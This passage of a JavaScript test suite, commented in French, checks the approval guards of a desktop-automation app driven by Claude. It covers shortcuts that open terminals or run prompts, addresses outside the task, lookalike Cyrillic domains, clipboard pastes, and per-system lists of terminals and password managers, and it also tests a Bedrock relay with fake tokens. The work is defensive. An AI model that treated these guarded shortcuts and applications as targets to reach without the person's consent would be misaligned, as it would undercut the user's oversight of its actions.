        'une tâche arrêtée à sa limite de tours rend sa conversation et ses gestes ; la reprise continue la même conversation, une capture neuve et la consigne de continuer ajoutées aux derniers résultats', { fin: c.res.fin, nSuite, fait: (c.res.fait || []).length, d: d.fin, n: rqD.length, msgs: msgs.length });
    }
    /* les requêtes de l'application, plus bas, se comptent depuis zéro */
    claude.requetes.length = 0;
  }
  console.log('═══ LES GARDE-FOUS DU PILOTAGE (dans Node seul)');
  {
    let G = null; try { G = require(path.join(__dirname, '..', 'bureau', 'garde.cjs')); } catch (e) { }
    if (!G) chk(false, 'les garde-fous du pilotage (bureau/garde.cjs) se chargent');
    else {
      /* les raccourcis qui ouvrent une invite ou un terminal : une liste fermée par système, sous les noms que Claude
         emploie (ceux d'ecran.cjs), tenus aussi par hold_key ; ni un autre raccourci, ni celui d'un autre système */
      const carteDe = (pf, nom, e) => { const v = G.nouvelleGarde({ tache: 'une tâche', plateforme: pf }).examiner(nom, e); return v.demande ? v.demande.action : ''; };
      const tenus = [['win32', 'key', 'super+r', /^ouvrir la fenêtre Exécuter de Windows \(Windows\+R\)/], ['win32', 'key', 'Win+R', /Exécuter/], ['win32', 'key', 'windows+shift+r', /Exécuter/], ['win32', 'key', 'Super_L+x', /^ouvrir le menu Windows\+X/], ['win32', 'hold_key', 'super+r', /Exécuter/],
        ['linux', 'key', 'ctrl+alt+t', /^ouvrir un terminal \(Ctrl\+Alt\+T\)$/], ['linux', 'key', 'Control_L+Alt_L+T', /terminal/], ['linux', 'key', 'alt+F2', /^ouvrir la fenêtre qui lance une commande \(Alt\+F2\)$/], ['linux', 'hold_key', 'alt+f2', /Alt\+F2/],
        ['darwin', 'key', 'cmd+space', /^ouvrir Spotlight \(Cmd\+Espace\)/], ['darwin', 'key', 'command+space', /Spotlight/], ['darwin', 'key', 'super+space', /Spotlight/]];
      const libres = [['win32', 'key', 'ctrl+s'], ['win32', 'key', 'super+e'], ['win32', 'key', 'ctrl+alt+t'], ['win32', 'key', 'r'], ['win32', 'hold_key', 'super'], ['linux', 'key', 'super+r'], ['linux', 'key', 'ctrl+t'], ['linux', 'key', 'F2'],
        ['darwin', 'key', 'cmd+c'], ['darwin', 'key', 'ctrl+space'], ['darwin', 'key', 'space'], ['win32', 'left_click', 'super'], ['linux', 'type', 'ctrl+alt+t']];
      const malTenus = tenus.filter(([pf, nom, t, re]) => !re.test(carteDe(pf, nom, { text: t, duration: 1 }))).map(x => x.slice(0, 3)), malLibres = libres.filter(([pf, nom, t]) => carteDe(pf, nom, { text: t, coordinate: [5, 5] }));
      chk(!malTenus.length && !malLibres.length,
        'un raccourci qui ouvre une invite ou un terminal demande l\'accord : Windows+R et Windows+X sous Windows, Ctrl+Alt+T et Alt+F2 sous Linux, Cmd+Espace sous macOS, sous les noms que Claude emploie ; ni un autre raccourci, ni celui d\'un autre système', { malTenus, malLibres });
      /* les adresses : avec leur protocole, « www. », un domaine courant, un chemin, un port, une adresse IP suivie d'un
         chemin, un courriel, dans l'ordre du texte ; ni un nom de fichier, ni un nombre, ni une abréviation ; l'hôte est
         celui qu'un navigateur ouvrirait ; un nom accentué, et un sosie en cyrillique, sont d'autres sites */
      const vues = G.adresses('Écrivez à Paul.Martin@Exemple.fr ou https://www.exemple.com/a?b=1, voir www.site.org. Le fichier rapport.pdf, notes.txt, notes.md, script.py, 3.14, M. Dupont, p.ex., à 12.30, la section 1.2.3.4 ; ailleurs.ru et 10.20.30.40:8080/x ; café.fr ; ailleurs.zzz/page ; https://exemple.com@autre.fr/ (voir lien.io).').map(x => x.cle);
      const sosie = G.adresses('https://exаmple.com').map(x => x.cle), vrai = G.adresses('https://example.com').map(x => x.cle);
      chk(vues.join() === ['courriel:paul.martin@exemple.fr', 'site:exemple.com', 'site:site.org', 'site:ailleurs.ru', 'site:10.20.30.40', 'site:xn--caf-dma.fr', 'site:ailleurs.zzz', 'site:autre.fr', 'site:lien.io'].join() && sosie.length === 1 && vrai.join() === 'site:example.com' && sosie[0] !== vrai[0],
        'une adresse web ou de courriel est reconnue (protocole, « www. », domaine courant, chemin, port, adresse IP suivie d\'un chemin), sans nom de fichier, nombre ni abréviation ; un nom accentué, ou son sosie en cyrillique, est un site à part', { vues, sosie, vrai });
      /* une tâche : ses adresses ne demandent rien (sans « www. », protocole ni majuscules) ; une autre, un accord par
         adresse et par tâche ; un refus vaut pour la tâche */
      const g = G.nouvelleGarde({ tache: 'Va sur exemple.com et écris à paul@exemple.fr', plateforme: 'linux' }), suite = [];
      const pas = (nom, e, o, oui) => { const v = g.examiner(nom, e || {}, o); suite.push(v.refus ? 'refus' : v.demande ? 'carte' : '-'); if (v.demande) g.repondre(v, oui); if (!v.refus && (!v.demande || oui)) g.jouee(v); return v; };
      pas('type', { text: 'https://www.exemple.com/connexion' }); pas('type', { text: ' PAUL@exemple.fr' }); pas('left_click', { coordinate: [5, 5] });
      const deux = pas('type', { text: 'Écrire à inconnu@ailleurs.fr, voir ailleurs.fr/page' }, null, true);
      pas('type', { text: ' inconnu@ailleurs.fr et ailleurs.fr/autre' }); pas('left_click', {});
      const non = pas('type', { text: 'autre.net' }, null, false), encore = pas('type', { text: 'http://AUTRE.net/x' });
      chk(suite.join() === '-,-,-,carte,-,-,carte,refus' && deux.demande.action === 'taper les adresses « inconnu@ailleurs.fr » et « ailleurs.fr/page », qui ne sont pas dans votre tâche'
        && /^Non jouée : la personne refuse que tu tapes l'adresse « autre\.net », absente de sa tâche\./.test(non.demande.erreur) && /^Non jouée : la personne a déjà refusé l'adresse « http:\/\/AUTRE\.net\/x » dans cette tâche\./.test(encore.refus || ''),
        'les adresses de la tâche ne demandent rien ; une autre, une carte, et un accord par adresse et par tâche ; refusée, elle l\'est pour toute la tâche, sans redemander', { suite, deux: deux.demande, non: non.demande, encore: encore.refus });
      /* une adresse écrite en morceaux, ou touche par touche, est vue entière, pas à travers un clic ; coller compte comme
         taper (le presse-papiers) ; une adresse lue dans une carte d'accord acceptée est accordée */
      suite.length = 0;
      pas('left_click', {}); pas('type', { text: 'quelque' }); const morceaux = pas('type', { text: '.org/page' }, null, false);
      pas('left_click', {}); pas('type', { text: '.org/page' });
      pas('left_click', {}); pas('type', { text: 'mot' }); pas('key', { text: 'period' }); pas('key', { text: 'f' }); const touche = pas('key', { text: 'r' }, null, false);
      pas('left_click', {}); const colle = pas('key', { text: 'ctrl+v' }, { presse: () => 'un texte collé depuis colle.io' }, false);
      g.apprendre('envoyer le courriel à marie@amis.fr'); pas('left_click', {}); pas('type', { text: 'marie@amis.fr' });
      chk(suite.join() === '-,-,carte,-,-,-,-,-,-,carte,-,carte,-,-' && /« quelque\.org\/page »/.test(morceaux.demande.action) && /« mot\.fr »/.test(touche.demande.action) && /^coller l'adresse « colle\.io », qui n'est pas dans votre tâche$/.test(colle.demande.action),
        'une adresse écrite en morceaux ou touche par touche est vue entière (pas à travers un clic) ; coller compte comme taper ; une adresse lue dans une carte acceptée n\'est plus redemandée', { suite, morceaux: morceaux.demande, touche: touche.demande, colle: colle.demande });
      /* un collage refusé, puis repris : la carte montre à la personne l'adresse du presse-papiers ; l'erreur que reçoit
         Claude dit pourquoi sans la citer (il n'a peut-être jamais vu ce que la personne a copié) */
      const gc = G.nouvelleGarde({ tache: 'remplis le formulaire', plateforme: 'win32' }), copie = () => 'mon code, voir secret-perso.fr/x';
      const c1 = gc.examiner('key', { text: 'ctrl+v' }, { presse: copie }); if (c1.demande) gc.repondre(c1, false);
      const c2 = gc.examiner('key', { text: 'shift+Insert' }, { presse: copie });
      chk(!!c1.demande && /« secret-perso\.fr\/x »/.test(c1.demande.action) && /^Non jouée : la personne refuse que tu colles le presse-papiers, qui contient une adresse absente de sa tâche\./.test(c1.demande.erreur) && !/secret-perso/.test(c1.demande.erreur)
        && !!c2.refus && /presse-papiers/.test(c2.refus) && !/secret-perso/.test(c2.refus),
        'un collage refusé, puis repris : la carte montre à la personne l\'adresse du presse-papiers, l\'erreur que reçoit Claude dit pourquoi sans la citer', { carte: c1.demande && c1.demande.action, erreur: c1.demande && c1.demande.erreur, ensuite: c2.refus });
      /* un raccourci accordé ne l'est que pour cette fois ; refusé, il l'est pour toute la tâche */
      suite.length = 0;
      pas('key', { text: 'alt+F2' }, null, true); pas('key', { text: 'alt+F2' }, null, false); const r3 = pas('key', { text: 'Alt_L+F2' });
      chk(suite.join() === 'carte,carte,refus' && /^Non jouée : la personne a déjà refusé ce raccourci \(Alt\+F2\) dans cette tâche\./.test(r3.refus || ''),
        'un raccourci accordé ne l\'est que pour cette fois ; refusé, il l\'est pour toute la tâche', { suite, r3: r3.refus });
      /* l'application qui recevrait l'action (I37) : le clavier va au premier plan, un geste de la souris au point visé
         (le curseur, sans coordonnée), un glisser à ses deux bouts ; rien à lire pour regarder, attendre ou bouger */
      const ci = typeof G.cibles === 'function' ? G.cibles : null;
      const vuesC = ci ? [ci('type', { text: 'a' }), ci('key', { text: 'Return' }), ci('hold_key', { text: 'shift' }), ci('left_click', { coordinate: [3, 4] }), ci('double_click', {}), ci('scroll', { coordinate: [5, 6], scroll_direction: 'down' }), ci('left_mouse_down', {}), ci('left_click_drag', { start_coordinate: [1, 2], coordinate: [7, 8] })]
        .concat(['screenshot', 'zoom', 'wait', 'mouse_move', 'cursor_position'].map(n => ci(n, { coordinate: [1, 1] }))).map(x => JSON.stringify(x)) : [];
      chk(vuesC.join(' ') === '[{"clavier":true}] [{"clavier":true}] [{"clavier":true}] [{"point":[3,4]}] [{"point":null}] [{"point":[5,6]}] [{"point":null}] [{"point":[1,2]},{"point":[7,8]}] [] [] [] [] []',
        'une action d\'entrée va au premier plan (le clavier) ou sous le point visé (la souris, aux deux bouts d\'un glisser) ; regarder, attendre ou bouger la souris ne demandent rien', vuesC);
      /* une liste fermée par système : les terminaux, les gestionnaires de mots de passe, les réglages du système et
         l'éditeur du registre, sous les noms que lit le processus d'aide (le processus ou la classe de la fenêtre sous
         Windows, WM_CLASS sous Linux, l'identifiant de l'application sous macOS) */
      const carteApp = (pf, a) => { const g = G.nouvelleGarde({ tache: 'une tâche', plateforme: pf }); const v = typeof g.applications === 'function' ? g.applications([a]) : {}; return v.demande ? v.demande.action : v.refus ? 'refus' : ''; };
      const tenuesA = [['win32', { nom: 'WindowsTerminal', classe: 'CASCADIA_HOSTING_WINDOW_CLASS' }, /^agir dans Windows Terminal, un terminal, qui lance des commandes$/], ['win32', { nom: 'cmd', classe: 'ConsoleWindowClass' }, /^agir dans l'invite de commandes, un terminal/],
        ['win32', { nom: 'python', classe: 'ConsoleWindowClass' }, /^agir dans la console de Windows, un terminal/], ['win32', { nom: 'pwsh.exe', classe: '' }, /^agir dans PowerShell, un terminal/], ['win32', { nom: 'KeePassXC', classe: 'Qt5QWindowIcon' }, /^agir dans KeePassXC, un gestionnaire de mots de passe$/],
        ['win32', { nom: 'SystemSettings', classe: 'ApplicationFrameWindow' }, /^agir dans les Paramètres de Windows, où se règle le système$/], ['win32', { nom: 'mmc', classe: 'MMCMainFrame' }, /^agir dans la console de gestion de Windows/], ['win32', { nom: 'regedit', classe: 'RegEdit_RegEdit' }, /^agir dans l'Éditeur du Registre, qui règle Windows en profondeur$/],
        ['linux', { nom: 'gnome-terminal-server', classe: 'Gnome-terminal' }, /^agir dans le Terminal de GNOME, un terminal/], ['linux', { nom: 'konsole', classe: 'konsole' }, /^agir dans Konsole/], ['linux', { nom: 'xterm', classe: 'XTerm' }, /^agir dans xterm, un terminal, qui lance des commandes$/],
        ['linux', { nom: 'keepassxc', classe: 'KeePassXC' }, /^agir dans KeePassXC, un gestionnaire de mots de passe$/], ['linux', { nom: 'gnome-control-center', classe: 'Gnome-control-center' }, /^agir dans les Paramètres de GNOME, où se règle le système$/],
        ['darwin', { nom: 'Terminal', classe: 'com.apple.Terminal' }, /^agir dans le Terminal, un terminal/], ['darwin', { nom: 'iTerm2', classe: 'com.googlecode.iterm2' }, /^agir dans iTerm/], ['darwin', { nom: '1Password', classe: 'com.1password.1password' }, /^agir dans 1Password, un gestionnaire de mots de passe$/],
        ['darwin', { nom: 'System Settings', classe: 'com.apple.systempreferences' }, /^agir dans les Réglages Système, où se règle le système$/]];
      const libresA = [['win32', { nom: 'EXCEL', classe: 'XLMAIN' }], ['win32', { nom: 'explorer', classe: 'CabinetWClass' }], ['win32', { nom: 'electron', classe: 'Chrome_WidgetWin_1' }], ['linux', { nom: 'firefox', classe: 'firefox' }], ['linux', { nom: 'libreoffice', classe: 'libreoffice-calc' }],
        ['darwin', { nom: 'Safari', classe: 'com.apple.Safari' }], ['linux', { nom: 'Terminal', classe: 'com.apple.Terminal' }], ['darwin', { nom: 'regedit', classe: '' }], ['win32', null], ['linux', undefined], ['darwin', {}]];
      const malA = tenuesA.filter(([pf, a, re]) => !re.test(carteApp(pf, a))).map(x => [x[0], x[1].nom, carteApp(x[0], x[1])]), malL = libresA.filter(([pf, a]) => carteApp(pf, a));
      chk(!malA.length && !malL.length,
        'une action qui irait à un terminal, un gestionnaire de mots de passe, les réglages du système ou l\'éditeur du registre demande l\'accord, d\'après une liste fermée par système ; ni une autre application, ni une inconnue, ni celle d\'un autre système', { malA, malL });
      /* une fois par application et par tâche ; une autre de la liste demande à son tour ; refusée, elle l'est pour la
         tâche, même au bout d'un glisser ; un glisser d'une application de la liste à une autre, une carte par bout */
      const ga = G.nouvelleGarde({ tache: 'range mes fichiers', plateforme: 'linux' }), suiteA = [];
      const T = { nom: 'konsole', classe: 'konsole' }, K = { nom: 'keepassxc', classe: 'KeePassXC' }, F = { nom: 'nautilus', classe: 'org.gnome.Nautilus' };
      const pasA = (g, apps, oui) => { if (typeof g.applications !== 'function') { suiteA.push('?'); return {}; } const v = g.applications(apps); suiteA.push(v.refus ? 'refus' : v.demande ? 'carte' : '-'); if (v.demande) g.repondre(v, oui); return v; };
      pasA(ga, [T], true); pasA(ga, [T]); pasA(ga, [F]); pasA(ga, [null]); pasA(ga, [undefined, F]);
      const nonK = pasA(ga, [K], false), encoreK = pasA(ga, [K]), versK = pasA(ga, [F, K]); pasA(ga, [T]);
      const gb = G.nouvelleGarde({ tache: 'une tâche', plateforme: 'linux' }), bouts = [pasA(gb, [T, K], true), pasA(gb, [T, K], true), pasA(gb, [T, K])].map(v => v.demande ? v.demande.action : v.refus || '-');
      chk(suiteA.join() === 'carte,-,-,-,-,carte,refus,refus,-,carte,carte,-'
        && /^Non jouée : la personne refuse que tu agisses dans KeePassXC \(un gestionnaire de mots de passe\)\. N'y fais rien dans cette tâche\. Pour agir ailleurs, clique d'abord dans une autre fenêtre/.test((nonK.demande || {}).erreur || '')
        && /^Non jouée : la personne a déjà refusé que tu agisses dans KeePassXC dans cette tâche\./.test(encoreK.refus || '') && versK.refus === encoreK.refus && /Konsole/.test(bouts[0]) && /KeePassXC/.test(bouts[1]) && bouts[2] === '-',
        'une application de la liste demande une fois par tâche ; une autre demande à son tour ; refusée, elle l\'est pour toute la tâche, même au bout d\'un glisser ; un glisser entre deux d\'entre elles, une carte par bout', { suiteA, nonK: nonK.demande, encoreK: encoreK.refus, bouts });
    }
    {
      /* dans la boucle (bureau/pilote.cjs), sur un faux écran : le raccourci refusé n'est pas joué, ni le reste de son
         tour, et Claude reçoit une erreur qui le dit ; l'adresse de courriel acceptée est tapée, puis n'est plus
         redemandée ; un collage refusé n'est pas joué ; le raccourci repris plus tard est refusé sans carte ; Claude sait
         que ces gestes attendent l'accord */
      let P = null; try { P = require(path.join(__dirname, '..', 'bureau', 'pilote.cjs')); } catch (e) { }
      const joues = [], cartes = [];
      const ecranG = { capturer: async () => ({ media: 'image/jpeg', data: '/9j/AAAA', w: 1280, h: 800 }), agir: async (nom, e) => { joues.push(nom + (e && e.text ? ':' + e.text : '')); return { texte: 'OK' }; } };
      claude.scenario = tour => tour === 0 ? [action('g1', 'key', { text: 'ctrl+alt+t' }), action('g2', 'type', { text: 'bonjour' })]
        : tour === 1 ? [action('g3', 'type', { text: 'inconnu@ailleurs.fr' }), action('g4', 'key', { text: 'ctrl+v' })]
        : tour === 2 ? [action('g5', 'type', { text: ' inconnu@ailleurs.fr, comme sur exemple.com' }), action('g6', 'key', { text: 'ctrl+alt+t' })]
        : [{ type: 'text', text: 'Fini.' }];
      process.env.ANTHROPIC_BASE_URL = 'http://127.0.0.1:' + fauxClaude.address().port;
      let res = null;
      try {
        res = await P.piloter({ tache: 'écris un mot sur exemple.com', cle: 'cle-essai', url: '', modele: 'claude-opus-5-5', ecran: ecranG, plateforme: 'linux', progres: () => {},
          presse: () => ' voir colle.io', accord: async q => { cartes.push(q); return !/terminal|colle/.test(q); } });
      } catch (e) { res = { fin: 'exception', texte: String(e && e.message || e) }; } finally { delete process.env.ANTHROPIC_BASE_URL; claude.scenario = null; }
      const rq = claude.requetes.slice(), dernier = k => (((rq[k] || { corps: {} }).corps.messages || []).slice(-1)[0] || { content: [] }).content;
      const t0 = dernier(1), t1 = dernier(2), t2 = dernier(3), de = (l, id) => (Array.isArray(l) && l.find(x => x.tool_use_id === 'toolu_' + id)) || {};
      chk(res.fin === 'fait' && rq.length === 4 && cartes.join(' | ') === 'ouvrir un terminal (Ctrl+Alt+T) | taper l\'adresse de courriel « inconnu@ailleurs.fr », qui n\'est pas dans votre tâche | coller l\'adresse « colle.io », qui n\'est pas dans votre tâche'
        && joues.join(' | ') === 'type:inconnu@ailleurs.fr | type: inconnu@ailleurs.fr, comme sur exemple.com' && res.actions === 2
        && de(t0, 'g1').is_error === true && /^Non jouée : la personne refuse ce raccourci \(Ctrl\+Alt\+T\), qui ouvre une invite ou un terminal\./.test(de(t0, 'g1').content) && de(t0, 'g2').is_error === true && /plus tôt dans ce tour/.test(de(t0, 'g2').content)
        && de(t1, 'g3').content === 'OK' && de(t1, 'g4').is_error === true && /^Non jouée : la personne refuse que tu colles le presse-papiers/.test(de(t1, 'g4').content) && !/colle\.io/.test(JSON.stringify(rq.map(q => q.corps.messages)))
        && de(t2, 'g5').content === 'OK' && de(t2, 'g6').is_error === true && /a déjà refusé ce raccourci/.test(de(t2, 'g6').content)
        && /attendent toujours l'accord de la personne/.test(JSON.stringify((rq[0] || { corps: {} }).corps.system || '')),
        'dans la boucle du pilotage, chaque action passe par la garde, par la carte de l\'accord : un raccourci refusé n\'est pas joué, ni le reste de son tour, et Claude reçoit une erreur claire ; une adresse acceptée est tapée, puis plus redemandée ; un collage refusé n\'est pas joué ; Claude le sait', { fin: res.fin, texte: res.texte, n: rq.length, cartes, joues, t0: Array.isArray(t0) && t0.map(x => [x.tool_use_id, x.is_error, x.content]), t1: Array.isArray(t1) && t1.map(x => [x.tool_use_id, x.is_error, x.content]), t2: Array.isArray(t2) && t2.map(x => [x.tool_use_id, x.is_error, x.content]) });
    }
    {
      /* l'application qui recevrait l'action (I37), dans la boucle (bureau/pilote.cjs) : un faux écran sous Windows, où
         Windows Terminal est au premier plan, Excel à gauche et KeePassXC en bas ; un clic met au premier plan ce qu'il
         touche. Claude tape d'abord (au terminal) : une carte, « Non », ni la frappe ni la suite du tour ; la touche
         suivante est refusée sans carte, de même un clic sur le terminal ; un clic sur Excel est joué, et la frappe qui
         le suit va à Excel, sans carte ; un clic sur KeePassXC : une carte, « Oui », puis plus de carte pour lui, au
         clavier comme au bout d'un glisser. Seules les actions d'entrée font lire l'application */
      let P = null; try { P = require(path.join(__dirname, '..', 'bureau', 'pilote.cjs')); } catch (e) { }
      const TERM = { nom: 'WindowsTerminal', classe: 'CASCADIA_HOSTING_WINDOW_CLASS' }, KEE = { nom: 'KeePassXC', classe: 'Qt5QWindowIcon' }, XLS = { nom: 'EXCEL', classe: 'XLMAIN' };
      const plan = { devant: TERM }, sousPoint = p => !p ? plan.devant : p[1] >= 500 ? KEE : p[0] < 500 ? XLS : TERM;
      const lus = [], joues = [], cartes = [];
      const ecranA = {
        capturer: async () => ({ media: 'image/jpeg', data: '/9j/AAAA', w: 1280, h: 800 }),
        destinataires: async cs => { lus.push(cs.map(c => c.clavier ? 'clavier' : JSON.stringify(c.point)).join('+')); return cs.map(c => c.clavier ? plan.devant : sousPoint(c.point)); },
        agir: async (nom, e) => { joues.push(nom + (e && e.text ? ':' + e.text : '')); if (/click/.test(nom) && e && e.coordinate) plan.devant = sousPoint(e.coordinate); return /^(screenshot|zoom)$/.test(nom) ? { image: { media: 'image/jpeg', data: '/9j/BBBB' } } : { texte: 'OK' }; }
      };
      claude.scenario = tour => tour === 0 ? [action('a1', 'screenshot'), action('a2', 'type', { text: 'dir' }), action('a3', 'left_click', { coordinate: [100, 100] })]
        : tour === 1 ? [action('a4', 'key', { text: 'Return' })]
        : tour === 2 ? [action('a5', 'left_click', { coordinate: [100, 100] }), action('a6', 'type', { text: 'bonjour' })]
        : tour === 3 ? [action('a7', 'left_click', { coordinate: [700, 100] })]
        : tour === 4 ? [action('a8', 'left_click', { coordinate: [100, 600] }), action('a9', 'type', { text: 'x' }), action('a10', 'key', { text: 'ctrl+c' })]
        : tour === 5 ? [action('a11', 'left_click_drag', { start_coordinate: [100, 100], coordinate: [100, 600] })]
        : [{ type: 'text', text: 'Fini.' }];
      process.env.ANTHROPIC_BASE_URL = 'http://127.0.0.1:' + fauxClaude.address().port;
      const n0 = claude.requetes.length;
      let res = null;
      try { res = P ? await P.piloter({ tache: 'remplis le tableau', cle: 'cle-essai', url: '', modele: 'claude-opus-5-5', ecran: ecranA, plateforme: 'win32', progres: () => {}, accord: async q => { cartes.push(q); return /KeePassXC/.test(q); } }) : { fin: 'absent' }; }
      catch (e) { res = { fin: 'exception', texte: String(e && e.message || e) }; } finally { delete process.env.ANTHROPIC_BASE_URL; claude.scenario = null; }
      const rq = claude.requetes.slice(n0), toutes = [].concat(...rq.map(q => ((q.corps.messages || []).slice(-1)[0] || { content: [] }).content).filter(Array.isArray));
      const de = id => toutes.find(x => x.tool_use_id === 'toolu_' + id) || {};
      chk(res.fin === 'fait' && rq.length === 7 && cartes.join(' | ') === 'agir dans Windows Terminal, un terminal, qui lance des commandes | agir dans KeePassXC, un gestionnaire de mots de passe'
        && joues.join(' | ') === 'screenshot | left_click | type:bonjour | left_click | type:x | key:ctrl+c | left_click_drag' && res.actions === 7
        && lus.join(' | ') === 'clavier | clavier | [100,100] | clavier | [700,100] | [100,600] | clavier | clavier | [100,100]+[100,600]'
        && de('a2').is_error === true && /^Non jouée : la personne refuse que tu agisses dans Windows Terminal \(un terminal\)\./.test(de('a2').content) && de('a3').is_error === true && /plus tôt dans ce tour/.test(de('a3').content)
        && de('a4').is_error === true && /^Non jouée : la personne a déjà refusé que tu agisses dans Windows Terminal dans cette tâche\./.test(de('a4').content) && de('a7').is_error === true && /a déjà refusé que tu agisses dans Windows Terminal/.test(de('a7').content)
        && ['a5', 'a6', 'a8', 'a9', 'a10', 'a11'].every(k => de(k).content === 'OK' && !de(k).is_error)
        && /toute action dans un terminal, un gestionnaire de mots de passe, les réglages du système ou l'éditeur du registre/.test(JSON.stringify((rq[0] || { corps: {} }).corps.system || '')),
        'dans la boucle, l\'application qui recevrait chaque action d\'entrée est lue (le premier plan pour le clavier, le point visé pour la souris) : un terminal refusé ne reçoit plus rien de la tâche, sans nouvelle carte ; un clic ailleurs reste permis ; un gestionnaire de mots de passe accepté ne redemande plus ; Claude le sait', { fin: res.fin, texte: res.texte, n: rq.length, cartes, joues, lus, actions: res.actions, resultats: toutes.map(x => [x.tool_use_id, x.is_error, x.content]) });
    }
    claude.requetes.length = 0;
  }
  console.log('═══ CLAUDE SUR AMAZON BEDROCK : LE RELAIS ET LE PILOTAGE (dans Node seul)');
  {
    /* le relais commun (relais.cjs) et la boucle du pilotage (bureau/pilote.cjs), par le SDK pour Bedrock (celui du
       bureau), contre le faux service pris pour « bedrock-mantle » : la même API Messages, sous /anthropic. Le poste
       d'essai n'a ni dossier ~/.aws ni clés AWS le temps de cette partie : seul le jeton de Bedrock identifie. */
    let R = null, P = null, sdk = null;
    const duBureau = n => require(require.resolve(n, { paths: [path.join(__dirname, '..', 'bureau')] }));
    try { R = require(path.join(__dirname, '..', 'relais.cjs')); P = require(path.join(__dirname, '..', 'bureau', 'pilote.cjs')); sdk = { AnthropicBedrockMantle: duBureau('@anthropic-ai/bedrock-sdk').AnthropicBedrockMantle, Anthropic: duBureau('@anthropic-ai/sdk') }; } catch (e) { }
    if (!R || !P || !sdk || typeof R.modeleBedrock !== 'function') chk(false, 'le relais, le pilotage et le SDK pour Amazon Bedrock se chargent', { relais: !!R, pilote: !!P, sdk: !!sdk, bedrock: !!(R && R.modeleBedrock) });
    else {
      const adresse = 'http://127.0.0.1:' + fauxClaude.address().port + '/anthropic', maison = fs.mkdtempSync(path.join(os.tmpdir(), 'blue-aws-'));
      const garde = {}; ['HOME', 'USERPROFILE', 'AWS_BEARER_TOKEN_BEDROCK', 'AWS_REGION', 'AWS_DEFAULT_REGION', 'AWS_PROFILE', 'AWS_ACCESS_KEY_ID', 'AWS_SECRET_ACCESS_KEY', 'AWS_SESSION_TOKEN', 'AWS_WEB_IDENTITY_TOKEN_FILE', 'AWS_CONTAINER_CREDENTIALS_RELATIVE_URI', 'AWS_CONTAINER_CREDENTIALS_FULL_URI', 'BLUE_IA_SERVICE', 'BLUE_IA_REGION', 'BLUE_IA_URL', 'BLUE_IA_MODELES', 'BLUE_IA_PROFIL', 'BLUE_IA_EFFORT'].forEach(k => { garde[k] = process.env[k]; delete process.env[k]; });
      process.env.HOME = maison; process.env.USERPROFILE = maison;
      const demander = messages => new Promise(ok => R.relais(JSON.stringify({ messages: messages, json: true }), (code, o) => ok(Object.assign({ code: code }, o)), () => {}));
      const MSG = [{ role: 'system', content: 'Tu es Blue. Réponds en JSON.' }, { role: 'assistant', content: 'ignoré' }, { role: 'user', content: '<demande>bonjour</demande>' }];
      try {
        /* le réglage : une région (ou l'adresse d'une passerelle, en https hors du poste), un modèle au préfixe « anthropic. » */
        let sansRegion = '', dehors = ''; try { R.regler({ service: 'bedrock', sdk: sdk }); } catch (e) { sansRegion = e.message; } try { R.regler({ service: 'bedrock', region: 'eu-west-3', url: 'http://ailleurs.exemple/anthropic', sdk: sdk }); } catch (e) { dehors = e.message; }
        const nu = R.regler({ service: 'bedrock', region: 'eu-west-3', sdk: sdk }), sansRien = await demander(MSG);
        process.env.AWS_BEARER_TOKEN_BEDROCK = 'jeton-bedrock';
        const pretJeton = R.etat().pret; R.regler({ service: 'bedrock', region: 'eu-west-3', url: adresse, modeles: ['claude-opus-5-5', 'anthropic.claude-opus-4-8'], sdk: sdk });
        claude.scenario = () => [{ type: 'text', text: '{"reponse":"D\'accord.","choix":0}' }];
        const n0 = claude.requetes.length, a = await demander(MSG), q = claude.requetes[n0] || { corps: {}, chemin: '' }, c = q.corps;
        chk(/aucune région/.test(sansRegion) && /https obligatoire/.test(dehors) && nu.service === 'bedrock-mantle.eu-west-3.api.aws' && nu.modeles.join() === 'anthropic.claude-opus-5-5' && nu.pret === false && sansRien.code === 503 && sansRien.erreur === 'aucune clé' && pretJeton === true
          && a.code === 200 && a.texte === '{"reponse":"D\'accord.","choix":0}' && a.modele === 'anthropic.claude-opus-5-5' && claude.requetes.length === n0 + 1 && /^\/anthropic\/v1\/messages/.test(q.chemin) && q.cle === 'jeton-bedrock'
          && c.model === 'anthropic.claude-opus-5-5' && c.max_tokens === 4096 && c.temperature === undefined && c.fallbacks === undefined && (c.output_config || {}).effort === 'low'
          && Array.isArray(c.system) && c.system.length === 1 && c.system[0].text === MSG[0].content && JSON.stringify(c.system[0].cache_control) === '{"type":"ephemeral"}' && JSON.stringify(c.messages) === JSON.stringify([{ role: 'user', content: MSG[2].content }]),
          'le relais sur Amazon Bedrock : sans région il refuse de se régler, sans identité AWS il n\'est pas prêt et rien ne part ; avec un jeton, l\'API Messages de Bedrock (/anthropic/v1/messages) par le SDK, le modèle au préfixe « anthropic. », le prompt système à part (avec son point de cache), l\'effort « low », sans température',
          { sansRegion, dehors, nu, sansRien, pretJeton, a, chemin: q.chemin, cle: q.cle, modele: c.model, max: c.max_tokens, effort: c.output_config, systeme: c.system, messages: c.messages });
        /* un modèle qui refuse la demande, ou que l'identité n'ouvre pas, laisse la place au suivant ; les pannes se disent avec les mots du relais */
        claude.refus = m => m === 'anthropic.claude-opus-5-5'; const n1 = claude.requetes.length, b = await demander(MSG), modelesB = claude.requetes.slice(n1).map(x => x.corps.model);
        claude.refus = () => true; const b2 = await demander(MSG); claude.refus = null;
        claude.statut = m => m === 'anthropic.claude-opus-5-5' ? 403 : 0; const d1 = await demander(MSG);
        claude.statut = () => 401; const d2 = await demander(MSG);
        claude.statut = () => 429; const d3 = await demander(MSG);
        claude.statut = () => 503; const d4 = await demander(MSG); claude.statut = null;
        /* le jeton du fichier ~/.blue/bedrock.cle, quand la variable n'y est pas : le client suit */
        delete process.env.AWS_BEARER_TOKEN_BEDROCK; fs.mkdirSync(path.join(maison, '.blue')); fs.writeFileSync(path.join(maison, '.blue', 'bedrock.cle'), 'jeton-du-fichier\n');
        const n2 = claude.requetes.length, f1 = await demander(MSG), cleF = (claude.requetes[n2] || {}).cle;
        chk(b.code === 200 && b.modele === 'anthropic.claude-opus-4-8' && modelesB.join() === 'anthropic.claude-opus-5-5,anthropic.claude-opus-4-8' && b2.code === 502 && b2.erreur === 'demande refusée par le modèle'
          && d1.code === 200 && d1.modele === 'anthropic.claude-opus-4-8' && d2.code === 401 && d2.erreur === 'clé refusée' && d3.code === 429 && d3.erreur === 'quota atteint' && d4.code === 502 && d4.erreur === 'service en panne (503)'
          && f1.code === 200 && cleF === 'jeton-du-fichier',
